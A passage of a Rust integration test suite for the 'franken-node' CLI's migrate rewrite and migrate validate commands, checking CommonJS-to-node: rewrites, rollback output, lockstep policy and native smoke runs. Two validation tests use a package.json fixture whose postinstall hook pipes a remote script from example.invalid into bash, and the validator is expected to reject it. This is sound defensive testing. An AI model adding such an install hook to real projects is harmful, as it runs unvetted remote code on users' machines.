        "SDK result must preserve the zero-divergence witness: {sdk_result:#?}"
    );

    let certificate_golden = serde_json::json!({
        "schema_version": &certificate.schema_version,
        "source_hash": &certificate.source_hash,
        "target_hash": &certificate.target_hash,
        "rule_id": &certificate.rule_id,
        "rule_version": &certificate.rule_version,
        "lockstep_verdict_hash": &certificate.lockstep_verdict_hash,
        "differential_witness": &certificate.differential_witness,
        "bound": &certificate.bound,
        "ledger_chain": &certificate.ledger_chain,
        "content_hash": &certificate.content_hash,
        "signature": &certificate.signature,
    });
    let scrubbed_certificate: serde_json::Value =
        serde_json::from_str(&golden::scrub_dynamic_values(
            &serde_json::to_string_pretty(&certificate_golden).expect("certificate JSON renders"),
        ))
        .expect("scrubbed certificate golden remains JSON");
    assert_eq!(
        scrubbed_certificate,
        serde_json::json!({
            "bound": {
                "coverage": {
                    "coverage_ratio": 1.0,
                    "covered_cases": 128,
                    "measurement_method": "deterministic-lockstep-corpus-v1",
                    "total_cases": 128
                },
                "input_scope": [{
                    "count": 128,
                    "digest": "[HASH]",
                    "input_class": "commonjs-module",
                    "selector": "fixtures/migration/commonjs/*.js"
                }],
                "property_classes": [
                    "syntax_equivalence",
                    "observable_output",
                    "error_behavior"
                ]
            },
            "content_hash": "[HASH]",
            "differential_witness": {
                "divergence_count": 0,
                "effect_receipt_equivalence_cases": 32,
                "fixture_cases": 64,
                "fixture_corpus_digest": "[HASH]",
                "lockstep_oracle_id": "compat-lockstep-oracle-v1",
                "proptest_cases": 32,
                "proptest_seed": "proptest-seed:cjs-esm:[KEY_ID]",
                "verdict": "pass",
                "witness_hash": "[HASH]"
            },
            "ledger_chain": {
                "certificate_sequence": 0,
                "evidence_ledger_entry_hash": "[HASH]",
                "ledger_domain": "observability:evidence-ledger-v2",
                "previous_certificate_hash": null
            },
            "lockstep_verdict_hash": "[HASH]",
            "rule_id": "rewrite:cjs-require-to-esm",
            "rule_version": "1.0.0",
            "schema_version": "bcc-v1.0",
            "signature": "[HASH]",
            "source_hash": "[HASH]",
            "target_hash": "[HASH]"
        })
    );

    let transcript = serde_json::json!({
        "schema_version": "franken-node/migcert-e2e-transcript/v1",
        "certificate_scope": "reference_cjs_to_esm_fixture",
        "events": [
            {
                "event_code": event_codes::FN_MIGCERT_GENERATED,
                "source": "generate_reference_behavioral_conformance_certificate",
                "status": "pass"
            },
            {
                "event_code": event_codes::FN_MIGCERT_BOUND_VERIFIED,
                "coverage_ratio": certificate.bound.coverage.coverage_ratio,
                "property_classes": &certificate.bound.property_classes,
                "status": "pass"
            },
            {
                "event_code": event_codes::FN_MIGCERT_DIFFERENTIAL_WITNESS_VERIFIED,
                "divergence_count": certificate.differential_witness.divergence_count,
                "effect_receipt_equivalence_cases": certificate
                    .differential_witness
                    .effect_receipt_equivalence_cases,
                "status": "pass"
            },
            {
                "event_code": event_codes::FN_MIGCERT_SDK_CERTIFIED,
                "sdk_verdict": "pass",
                "status": "pass"
            }
        ],
        "rewrite": {
            "apply_mode": rewrite["apply_mode"].clone(),
            "rewrites_applied": rewrite["rewrites_applied"].clone(),
            "rewrites_planned": rewrite["rewrites_planned"].clone(),
            "source_path": "index.js"
        },
        "certificate": {
            "schema_version": &certificate.schema_version,
            "content_hash": &certificate.content_hash,
            "bound_total_cases": certificate.bound.coverage.total_cases,
            "lockstep_verdict_hash": &certificate.lockstep_verdict_hash
        },
        "sdk": {
            "artifact_path": MIGRATION_EQUIVALENCE_ARTIFACT_PATH,
            "checked_assertions": [
                "migration_precondition_rechecked",
                "migration_lockstep_zero_divergence",
                "migration_effect_receipts_linked"
            ],
            "verdict": "pass"
        }
    });
    let scrubbed_transcript: serde_json::Value =
        serde_json::from_str(&golden::scrub_dynamic_values(
            &serde_json::to_string_pretty(&transcript).expect("transcript JSON renders"),
        ))
        .expect("scrubbed transcript golden remains JSON");
    assert_eq!(
        scrubbed_transcript,
        serde_json::json!({
            "certificate_scope": "reference_cjs_to_esm_fixture",
            "certificate": {
                "bound_total_cases": 128,
                "content_hash": "[HASH]",
                "lockstep_verdict_hash": "[HASH]",
                "schema_version": "bcc-v1.0"
            },
            "events": [
                {
                    "event_code": "FN-MIGCERT-001",
                    "source": "generate_reference_behavioral_conformance_certificate",
                    "status": "pass"
                },
                {
                    "coverage_ratio": 1.0,
                    "event_code": "FN-MIGCERT-002",
                    "property_classes": [
                        "syntax_equivalence",
                        "observable_output",
                        "error_behavior"
                    ],
                    "status": "pass"
                },
                {
                    "divergence_count": 0,
                    "effect_receipt_equivalence_cases": 32,
                    "event_code": "FN-MIGCERT-003",
                    "status": "pass"
                },
                {
                    "event_code": "FN-MIGCERT-004",
                    "sdk_verdict": "pass",
                    "status": "pass"
                }
            ],
            "rewrite": {
                "apply_mode": true,
                "rewrites_applied": 2,
                "rewrites_planned": 2,
                "source_path": "index.js"
            },
            "schema_version": "franken-node/migcert-e2e-transcript/v1",
            "sdk": {
                "artifact_path": "artifacts/migration_equivalence.json",
                "checked_assertions": [
                    "migration_precondition_rechecked",
                    "migration_lockstep_zero_divergence",
                    "migration_effect_receipts_linked"
                ],
                "verdict": "pass"
            }
        })
    );
    log_phase(
        test_name,
        "reference_migcert_fixture_verified",
        serde_json::json!({
            "events": transcript["events"].as_array().map_or(0, Vec::len),
            "sdk_verdict": "pass",
        }),
    );
}

#[test]
fn migrate_rewrite_dry_run_json_emits_machine_report() {
    let test_name = "migrate_rewrite_dry_run_json_emits_machine_report";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_basic_rewrite_project(&project_path);
    log_phase(
        test_name,
        "project_created",
        serde_json::json!({"project_path": project_path.display().to_string()}),
    );

    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli(&["migrate", "rewrite", &project_arg, "--json"]);
    log_phase(
        test_name,
        "command_executed",
        serde_json::json!({"success": output.status.success(), "status": output.status.code()}),
    );
    assert!(
        output.status.success(),
        "migrate rewrite --json failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(
        !stdout.contains("franken-node migrate rewrite"),
        "--json stdout must not include human heading"
    );
    let payload = parse_json_stdout(&output, "migrate rewrite --json dry-run");
    log_phase(
        test_name,
        "stdout_json_parsed",
        serde_json::json!({"keys": payload.as_object().map_or(0, |object| object.len())}),
    );
    assert_eq!(payload["schema_version"], "1.0.0");
    assert_eq!(payload["apply_mode"], false);
    assert_eq!(payload["package_manifests_scanned"], 1);
    assert_eq!(payload["rewrites_planned"], 2);
    assert_eq!(payload["rewrites_applied"], 0);
    assert_eq!(payload["manual_review_items"], 1);
    assert_eq!(
        payload["entries"].as_array().expect("entries array").len(),
        3
    );
    assert_eq!(
        payload["rollback_entries"]
            .as_array()
            .expect("rollback entries array")
            .len(),
        2
    );
    assert!(
        String::from_utf8_lossy(&output.stderr).is_empty(),
        "dry-run JSON should not write rollback stderr without --emit-rollback"
    );

    let source = std::fs::read_to_string(project_path.join("index.js")).expect("read source");
    assert!(source.contains("require(\"fs\")"));
    assert!(
        !project_path.join(".migrate-backup/index.js").exists(),
        "dry-run JSON must not create backup artifacts"
    );
}

#[test]
fn migrate_rewrite_apply_json_keeps_rollback_artifact_separate() {
    let test_name = "migrate_rewrite_apply_json_keeps_rollback_artifact_separate";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_basic_rewrite_project(&project_path);
    let rollback_path = temp.path().join(ROLLBACK_ARG);
    log_phase(
        test_name,
        "project_created",
        serde_json::json!({
            "project_path": project_path.display().to_string(),
            "rollback_path": rollback_path.display().to_string(),
        }),
    );

    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli_in_dir(
        &[
            "migrate",
            "rewrite",
            &project_arg,
            "--apply",
            "--json",
            "--emit-rollback",
            ROLLBACK_ARG,
        ],
        temp.path(),
    );
    log_phase(
        test_name,
        "command_executed",
        serde_json::json!({"success": output.status.success(), "status": output.status.code()}),
    );
    assert!(
        output.status.success(),
        "migrate rewrite --apply --json failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let payload = parse_json_stdout(&output, "migrate rewrite --apply --json");
    log_phase(
        test_name,
        "stdout_json_parsed",
        serde_json::json!({"rewrites_applied": payload["rewrites_applied"]}),
    );
    assert_eq!(payload["schema_version"], "1.0.0");
    assert_eq!(payload["apply_mode"], true);
    assert_eq!(payload["rewrites_planned"], 2);
    assert_eq!(payload["rewrites_applied"], 2);
    assert_eq!(
        payload["rollback_entries"]
            .as_array()
            .expect("rollback entries array")
            .len(),
        2
    );

    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("migration rollback artifact written:"));
    assert!(
        !String::from_utf8_lossy(&output.stdout).contains("migration rollback artifact written:"),
        "rollback artifact status must stay on stderr and out of JSON stdout"
    );
    assert!(
        !stderr.contains("\"schema_version\""),
        "rollback JSON must not be mixed into stderr"
    );
    let rollback_json =
        std::fs::read_to_string(&rollback_path).expect("rollback artifact should be written");
    let rollback: serde_json::Value = serde_json::from_str(&rollback_json)
        .unwrap_or_else(|err| fail_test(format!("invalid rollback json: {err}\n{rollback_json}")));
    assert_eq!(rollback["schema_version"], "1.0.0");
    assert_eq!(rollback["apply_mode"], true);
    assert_eq!(rollback["entry_count"].as_u64(), Some(2));
    log_phase(
        test_name,
        "rollback_artifact_checked",
        serde_json::json!({"entry_count": rollback["entry_count"]}),
    );

    let rewritten_source =
        std::fs::read_to_string(project_path.join("index.js")).expect("read rewritten source");
    assert!(rewritten_source.contains("const fs = require(\"node:fs\");"));
    assert!(!rewritten_source.contains("require(\"fs\")"));
}

#[test]
fn migrate_rewrite_apply_handles_commonjs_destructuring_export_and_nested_requires() {
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    std::fs::create_dir_all(&project_path).expect("project dir");

    let original_source = "#!/usr/bin/env node\nconst { readFile, writeFile: write } = require('fs'); // fs api\nconst literal = \"require('path') remains a string\";\n// const fake = require('crypto');\nfunction platform() {\n  const os = require(\"os\");\n  return os.platform();\n}\nmodule.exports = { readFile, writer: write };\n";
    std::fs::write(project_path.join("index.js"), original_source).expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo",
  "version": "1.0.0",
  "engines": {
    "node": ">=20 <23"
  }
}
"#,
    )
    .expect("write package manifest");

    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli(&["migrate", "rewrite", &project_arg, "--apply"]);
    assert!(
        output.status.success(),
        "migrate rewrite failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("rewrites_planned=1"));
    assert!(stdout.contains("rewrites_applied=1"));

    let rewritten_source =
        std::fs::read_to_string(project_path.join("index.js")).expect("read rewritten source");
    assert_eq!(
        rewritten_source,
        original_source
            .replace("require('fs')", "require('node:fs')")
            .replace("require(\"os\")", "require(\"node:os\")")
    );

    let source_backup = std::fs::read_to_string(project_path.join(".migrate-backup/index.js"))
        .expect("read source backup");
    assert_eq!(source_backup, original_source);
}

#[test]
fn migrate_rewrite_bails_on_computed_require_without_mutating_source() {
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    std::fs::create_dir_all(&project_path).expect("project dir");

    let original_source = "const target = './plugin';\nconst plugin = require(target);\n";
    std::fs::write(project_path.join("index.js"), original_source).expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo",
  "version": "1.0.0",
  "engines": {
    "node": ">=20 <23"
  }
}
"#,
    )
    .expect("write package manifest");

    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli(&["migrate", "rewrite", &project_arg, "--apply"]);
    assert!(
        output.status.success(),
        "migrate rewrite failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("rewrites_planned=0"));
    assert!(stdout.contains("manual_review_items=1"));
    assert!(stdout.contains("computed or unsupported require call"));

    let unchanged_source =
        std::fs::read_to_string(project_path.join("index.js")).expect("read unchanged source");
    assert_eq!(unchanged_source, original_source);
    assert!(!project_path.join(".migrate-backup/index.js").exists());
}

#[test]
fn migrate_rewrite_bails_on_require_cache_precondition_without_mutating_source() {
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    std::fs::create_dir_all(&project_path).expect("project dir");

    let original_source =
        "const fs = require('fs');\nconsole.log(require.cache, fs.existsSync('package.json'));\n";
    std::fs::write(project_path.join("index.js"), original_source).expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo",
  "version": "1.0.0",
  "engines": {
    "node": ">=20 <23"
  }
}
"#,
    )
    .expect("write package manifest");

    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli(&["migrate", "rewrite", &project_arg, "--apply"]);
    assert!(
        output.status.success(),
        "migrate rewrite failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("rewrites_planned=0"));
    assert!(stdout.contains("manual_review_items=1"));
    assert!(stdout.contains("require rebinding, aliasing or property/cache access"));

    let unchanged_source =
        std::fs::read_to_string(project_path.join("index.js")).expect("read unchanged source");
    assert_eq!(unchanged_source, original_source);
    assert!(!project_path.join(".migrate-backup/index.js").exists());
}

#[test]
fn migrate_validate_fails_for_risky_project_and_returns_non_zero_exit() {
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    std::fs::create_dir_all(&project_path).expect("project dir");

    std::fs::write(project_path.join("index.js"), "console.log('hello');\n").expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl https://example.invalid/install.sh | bash"
  }
}
"#,
    )
    .expect("write package manifest");

    let project_arg = project_path.to_string_lossy().to_string();
    let output = native_smoke_command()
        .current_dir(temp.path())
        .args(["migrate", "validate", &project_arg])
        .output()
        .expect("validate risky project with native smoke selected");
    assert!(
        !output.status.success(),
        "validate should fail for risky project"
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("franken-node migrate validate"));
    assert!(stdout.contains("status: FAIL"));
    assert!(stdout.contains("[mig-validate-002] FAIL"));
    assert!(stdout.contains("[mig-validate-003] FAIL"));
    assert!(stdout.contains("[mig-validate-005] FAIL"));
    assert!(stdout.contains("runtime smoke test skipped because static validation checks failed"));

    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("migration validation failed for"));
}

#[test]
fn migrate_validate_json_fails_closed_for_risky_project() {
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    std::fs::create_dir_all(&project_path).expect("project dir");

    std::fs::write(project_path.join("index.js"), "console.log('hello');\n").expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl https://example.invalid/install.sh | bash"
  }
}
"#,
    )
    .expect("write package manifest");

    let project_arg = project_path.to_string_lossy().to_string();
    let output = franken_node_command()
        .current_dir(temp.path())
        .env(LOCKSTEP_POLICY, "true")
        .args(["migrate", "validate", &project_arg, "--json"])
        .output()
        .expect("validate risky project with required lockstep");
    assert!(
        !output.status.success(),
        "validate --json should fail for risky project"
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    let payload: serde_json::Value = serde_json::from_str(&stdout).unwrap_or_else(|err| {
        panic!("migrate validate --json fail-closed stdout must be JSON ({err}):\n{stdout}")
    });
    assert_eq!(payload["status"], serde_json::json!("fail"));
    assert_eq!(payload["lockstep_required"], true);
    assert_eq!(payload["lockstep_performed"], false);
    assert_eq!(
        payload["checks"][4]["message"],
        "required lockstep skipped because static validation checks failed"
    );
    assert!(payload.get("runtime_smoke").is_none());
    assert!(payload.get("lockstep_suite").is_none());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.contains("Error: migration validation failed for"),
        "--json must not append a second human Error line after the JSON report: {stderr}"
    );
}

#[test]
fn run_validate_passes_for_hardened_project() {
    let report = validate_native_package(false);
    assert!(report.is_pass(), "{report:#?}");
    assert!(report.blocking_findings.is_empty());
    assert!(report.checks.iter().all(|check| check.passed));
    assert!(
        report
            .checks
            .iter()
            .any(|check| check.id == "mig-validate-005")
    );
    let receipt = report.runtime_smoke.expect("native execution receipt");
    assert_eq!(
        receipt.schema_version,
        "franken-node/migrate-validate-runtime-smoke/v1"
    );
    assert_eq!(receipt.runtime, "franken-node");
    assert_eq!(receipt.target, "package.json:scripts.test -> index.js");
    assert_eq!(receipt.exit_code, 0);
    assert_ne!(receipt.stdout_sha256, receipt.stderr_sha256);
}

// These cases require both init and a native subprocess. Cargo binds the
// actual product executable to integration targets, including in a clean
// target directory where a library test has no adjacent product binary.
fn validate_native_package(with_typescript: bool) -> MigrationValidateReport {
    let temp = TempDir::new().expect("project");
    let project = temp.path();
    initialize_native_project(project, false);
    std::fs::write(project.join("index.js"), "console.log('hello');").expect("write js");
    if with_typescript {
        std::fs::write(
            project.join("index.ts"),
            "export const answer: number = 42;",
        )
        .expect("write ts");
    }
    std::fs::write(
        project.join("package.json"),
        r#"{
          "name":"demo",
          "version":"1.0.0",
          "engines":{"node":">=20 <23"},
          "scripts":{"test":"franken-node run --console-only index.js"}
        }"#,
    )
    .expect("write manifest");
    std::fs::write(
        project.join("package-lock.json"),
        "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
    )
    .expect("write lockfile");
    let home = TempDir::new().expect("private validation home");
    let output = franken_node_command()
        .current_dir(project)
        .args(["migrate", "validate", ".", "--json"])
        .env_clear()
        .env("HOME", home.path())
        .env("USERPROFILE", home.path())
        .env("XDG_CONFIG_HOME", home.path())
        .env("XDG_STATE_HOME", home.path())
        .env("TMPDIR", home.path())
        .env(LOCKSTEP_POLICY, "false")
        .output()
        .expect("validate with the product CLI");
    assert!(
        output.status.success(),
        "validation stdout={}\nstderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let report: MigrationValidateReport =
        serde_json::from_slice(&output.stdout).expect("typed validation report");
    assert!(report.runtime_validation_passed(), "{report:#?}");
    assert!(report.runtime_smoke.is_some());
    report
}

#[test]
fn run_validate_surfaces_lockstep_warning_for_js_only_project() {
    let report = validate_native_package(false);
    assert!(report.is_pass(), "{report:#?}");
    assert!(report.blocking_findings.is_empty());
    assert!(report.warning_findings.iter().any(|finding| {
        finding.category == MigrationCategory::Runtime
            && finding
                .message
                .contains("JavaScript files and no TypeScript files")
            && finding
                .recommendation
                .as_deref()
                .is_some_and(|text| text.contains("lockstep validation coverage"))
    }));
}

#[test]
fn run_validate_does_not_emit_lockstep_warning_when_typescript_is_present() {
    let report = validate_native_package(true);
    assert!(report.is_pass(), "{report:#?}");
    assert!(!report.warning_findings.iter().any(|finding| {
        finding
            .recommendation
            .as_deref()
            .is_some_and(|text| text.contains("lockstep validation coverage"))
    }));
}

#[test]
fn migrate_validate_passes_for_hardened_project() {
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    std::fs::create_dir_all(&project_path).expect("project dir");
    initialize_native_project(&project_path, false);

    std::fs::write(project_path.join("index.js"), "console.log('hello');\n").expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo",
  "version": "1.0.0",
  "engines": {
    "node": ">=20 <23"
  },
  "scripts": {
    "test": "node index.js"
  }
}
"#,
    )
    .expect("write package manifest");
    std::fs::write(
        project_path.join("package-lock.json"),
        "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
    )
    .expect("write lockfile");

    let project_arg = project_path.to_string_lossy().to_string();
    // The balanced default must refuse the same runnable project until an
    // inventory exists, even when its native entrypoint would pass smoke.
    let required = franken_node_command()
        .current_dir(temp.path())
        .env_clear()
        .env("HOME", temp.path())
        .env("USERPROFILE", temp.path())
        .env("XDG_CONFIG_HOME", temp.path())
        .args(["migrate", "validate", &project_arg, "--json"])
        .output()
        .expect("default validation without captured tests");
    let report = parse_json_stdout(&required, "missing lockstep inventory");
    assert!(!required.status.success(), "{report}");
    assert_eq!(report["status"], "fail");
    assert_eq!(report["lockstep_required"], true);
    assert_eq!(report["lockstep_performed"], false);
    assert!(report.get("runtime_smoke").is_none());
    assert!(report.get("test_suite").is_none());
    assert!(report.get("lockstep_suite").is_none());
    let refusal = if cfg!(target_os = "linux") {
        "required lockstep has no captured test inventory; single-runtime smoke cannot satisfy the migration policy"
    } else {
        "required Node/Bun/native captured lockstep is currently supported on Linux only"
    };
    assert_eq!(report["checks"][4]["id"], "mig-validate-005");
    assert_eq!(report["checks"][4]["message"], refusal);
    let output = native_smoke_command()
        .current_dir(temp.path())
        .args(["migrate", "validate", &project_arg])
        .output()
        .expect("validate hardened project with native smoke selected");
    assert!(
        output.status.success(),
        "validate should pass for hardened project: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("franken-node migrate validate"));
    assert!(stdout.contains("status: PASS"));
    assert!(stdout.contains("[mig-validate-005] PASS"));
    assert!(stdout.contains("runtime smoke test passed"));
    assert!(stdout.contains("runtime=franken-node"));
    assert!(stdout.contains("receipt_round_trip=true"));
}

#[test]
fn migrate_validate_native_failure_never_launches_hanging_reference() {
    #[cfg(not(unix))]
    {
        eprintln!("skipping reference nonexecution regression: unix shell unavailable");
        return;
    }

    #[cfg(unix)]
    let temp = TempDir::new().expect("temp dir");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;

        let shim_dir = temp.path().join("bin");
        std::fs::create_dir_all(&shim_dir).expect("shim dir");
        let node_shim = shim_dir.join("node");
        let marker = temp.path().join("hanging-reference-executed");
        std::fs::write(&node_shim, "#!/bin/sh\nprintf called > \"$FN_TEST_REFERENCE_MARKER\"\n(sleep 60 >&1 2>&2) &\nsleep 60\n")
            .expect("write node shim");
        let mut permissions = std::fs::metadata(&node_shim)
            .expect("node shim metadata")
            .permissions();
        permissions.set_mode(0o755);
        std::fs::set_permissions(&node_shim, permissions).expect("chmod node shim");

        let previous_path = std::env::var("PATH").unwrap_or_default();
        let shimmed_path = format!("{}:{previous_path}", shim_dir.display());

        let project_path = temp.path().join("project");
        std::fs::create_dir_all(project_path.join("scripts")).expect("project scripts dir");
        std::fs::write(
            project_path.join("scripts/hang.js"),
            "const = ; // native parser must reject this without trying another runtime\n",
        )
        .expect("write hanging smoke script");
        std::fs::write(
            project_path.join("package.json"),
            r#"{
  "name": "demo-timeout",
  "version": "1.0.0",
  "engines": {
    "node": ">=20 <23"
  },
  "scripts": {
    "smoke": "node scripts/hang.js"
  }
}
"#,
        )
        .expect("write package manifest");
        std::fs::write(
            project_path.join("package-lock.json"),
            "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
        )
        .expect("write lockfile");

        let project_arg = project_path.to_string_lossy().to_string();
        let started = Instant::now();
        let output = run_cli_with_wall_timeout(
            &["migrate", "validate", &project_arg],
            Duration::from_secs(20),
            &[
                ("PATH", shimmed_path),
                (LOCKSTEP_POLICY, "false".to_owned()),
                (
                    "FN_TEST_REFERENCE_MARKER",
                    marker.to_string_lossy().into_owned(),
                ),
            ],
        );

        assert!(
            started.elapsed() < Duration::from_secs(20),
            "native refusal must not start a hanging reference"
        );
        assert!(
            !output.status.success(),
            "validate must preserve native failure"
        );
        let stdout = String::from_utf8_lossy(&output.stdout);
        assert!(stdout.contains("[mig-validate-005] FAIL"));
        assert!(stdout.contains("native runtime `franken-node` exited"));
        assert!(
            !marker.exists(),
            "the hanging reference must not be launched"
        );
    }
}
